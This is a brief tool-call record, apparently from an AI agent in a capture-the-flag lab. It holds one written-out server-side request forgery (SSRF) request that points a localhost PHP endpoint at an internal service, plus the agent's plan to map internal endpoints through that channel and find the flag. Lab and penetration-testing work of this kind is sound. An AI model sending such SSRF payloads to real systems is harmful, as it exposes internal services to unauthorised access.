# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 回显 /sku_validation 响应则测绘其参数面，随后测 /sku_process","directly_call_identifier":"ssrf_probe_sku_validation","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"url=http://127.0.0.1:4455/sku_validation","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"next_movements":[{"content":"经 SSRF 通道测绘 /sku_validation 与 /sku_process 参数面并定位 flag","id":"ssrf_probe_validation_process","op":"add"},{"id":"ssrf_probe_validation_process","op":"doing"}]}
```

